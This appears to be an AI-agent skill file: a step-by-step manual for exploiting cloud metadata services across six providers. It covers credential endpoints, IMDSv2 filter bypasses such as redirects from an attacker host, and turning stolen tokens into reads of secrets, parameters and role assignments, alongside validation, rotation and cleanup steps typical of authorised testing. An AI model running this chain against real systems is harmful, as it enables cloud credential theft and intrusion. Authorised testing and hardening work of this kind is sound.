---
name: cloud-metadata-deepdive
description: "Metadata services: IMDSv2, GCP/Azure endpoints, IAM chains"
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [security, cloud, metadata, iam]
    related_skills: [ssrf-cloud-deepdive, aws-privilege-escalation, cloud-sec]
---

# Cloud Metadata Deepdive

Per-provider metadata exploitation manual, one level below ssrf-cloud-deepdive (which covers 169.254.169.254 basics and generic SSRF bypass). Use when SSRF or a foothold reaches metadata and you need provider wire formats, IMDSv2 mechanics, recursive credential paths, and the token → IAM → validated-cred chain.

## When to Use
- IMDS reachable on AWS/GCP/Azure/Alibaba/Tencent/OCI; bypassing an IMDSv2 PUT-only filter; turning a token into validated cloud credentials.
- Auditing fleet IMDS posture (`ec2 describe-instances --query MetadataOptions`).

## Procedure
1. **Fingerprint provider, read recursive paths.**
   - AWS IMDSv1: `latest/meta-data/iam/security-credentials/` → role → JSON creds blob. Also `iam/info`, `user-data`, `dynamic/instance-identity/document` (account+region), `network/interfaces/macs/<mac>/vpc-id`. ECS: `169.254.170.2` + env `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` (path-keyed). Lambda: env vars only.
   - AWS IMDSv2: token = `PUT /latest/api/token` + `X-aws-ec2-metadata-token-ttl-seconds: 21600`; replay as `X-aws-ec2-metadata-token` header. Token is IP/TTL-bound; re-PUT to refresh.
   - GCP: `metadata.google.internal` (`metadata`, `0.0.0.0` in containers) + `Metadata-Flavor: Google`. `computeMetadata/v1/instance/?recursive=true`; token at `instance/service-accounts/default/token`; email/scopes/identity under `default/`; `project/project-id`, `project/attributes/ssh-keys`.
   - Azure: `/metadata/instance?api-version=2021-02-01` (bump on 400) + `Metadata: true`. MSI: `/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/`; multi-identity → `&client_id=<id>`; `resource=https://vault.azure.net` → Key Vault bearer → `https://<vault>.vault.azure.net/secrets/<name>?api-version=7.3`. Fabric marker 168.63.129.16 (WireServer/ws-mana) confirms Azure.
   - Alibaba: `latest/meta-data/`, RAM creds `ram/security-credentials/<role>` (SecurityToken). Tencent: `latest/meta-data/cam/security-credentials/<role>`. OCI: `/opc/v2/all/` + `Authorization: Bearer Oracle` (v1 headerless).
   Check: raw request+response pair per provider; role/identity names captured.
2. **Bypass IMDSv2 PUT-only filters (ordered).**
   - 307 redirect: Go/http.Client preserves method, fetch/curl -L won't — 307 from your host to `/latest/api/token` through fetch-based SSRF (canonical bypass).
   - Header casing/duplication: `x-aws-ec2-metadata-token` vs canonical — proxies normalizing one spelling let the other through a denylist.
   - Hop-limit: IMDSv2 defaults hop-limit 1; a proxy hop drops it to 0 → IMDSv2 refuses while IMDSv1 keeps answering (that failure proves the instance runs IMDSv1, not hardening).
   - Provider quirks: GCP header folding (`\t Google`) on old parsers, `0.0.0.0` vs hostname filters; Azure `Metadata: true` duplication, query/fragment `api-version` shuffle.
   Check: one bypass with request+response pair; note hop-limit/TTL interplay if IMDSv2 refused.
3. **Token → IAM chain.**
   - AWS: export creds, `aws sts get-caller-identity`, then `iam list-attached-role-policies`/`list-roles` (if allowed), then data plane: s3 ls, secretsmanager get-secret-value, ssm get-parameters-by-path --with-decryption.
   - GCP: raw bearer calls (`curl -H "Authorization: Bearer <tok>" https://www.googleapis.com/cloudresourcemanager/v1/projects`); scopes from `.../default/scopes` dictate the plane.
   - Azure: ARM `https://management.azure.com/subscriptions?api-version=2020-01-01` with bearer, then `.../Microsoft.Authorization/roleAssignments`.
   - Alibaba/Tencent: STS token with SecurityToken → `--sts-token` / `TENCENTCLOUD_TOKEN`.
   Check: one cross-plane read (secret/object/policy) not reachable from the original foothold.
4. **Validate credentials before claiming.** AWS: `sts get-caller-identity` (403 on enumeration ≠ dead token). GCP: `https://oauth2.googleapis.com/tokeninfo?access_token=` (scopes/aud/exp). Azure: decode JWT `exp`/`aud` locally AND one ARM call (401 vs 403 distinguishes invalid vs unscoped). Record the validation method per token.
   Check: validation output quoted (caller ARN/uniqueId, scopes, exp).
5. **Negative control + containment.** Rerun the same request off-cloud: expect timeout/refusal — proves the path is metadata, not an open proxy. Report flags IMDSv2+hop-limit-1 and rotation for every role touched.
   Check: control output quoted; rotation list complete.

## Pitfalls
- IMDSv2 token is IP-bound: SSRF via NAT changes egress IP → 401 despite correct header; fetch token through the same egress path.
- GET on `/latest/api/token` → 405; some clients convert PUT→GET on redirect (the 307 nuance).
- Azure missing `Metadata: true` → 400 not 403 — easy to misread as "blocked".
- Instance-profile JSON has `Code: Success|Failure` — a Failure blob still parses creds-shaped.
- GCP `0.0.0.0` works in Docker, not bare VMs.
- Valid token + 403 = scope gap, not invalid — check tokeninfo/get-caller-identity first.

## Verification (MANDATORY)
- **Fresh reproduce:** rerun the whole chain (metadata → bypass → token → validated call) scripted, nothing reused.
- **Negative control:** same requests from non-cloud host must fail; quote it.
- **60s artifact check:** within 60s, log must contain provider raw pairs, bypass evidence, validation output, negative control, rotation list.
- **Verdict:** print `CONFIRMED` with the validated caller identity, or `REJECTED` with the failing step — then delete captured tokens and grep logs for `SecretAccessKey|access_token|SecurityToken` (zero remnants).

## Handoff
- aws-privilege-escalation — after `get-caller-identity`, continue policy/role escalation there.
- azure-privilege-escalation (new) — MSI token → ARM enumeration → roleAssignment pivots.
- gcp-misconfig (new) — GCP scopes → project IAM misconfig, service-account impersonation.
- cloud-sec — fleet IMDS posture (enforce IMDSv2, hop-limit 1, metadata off where unused).
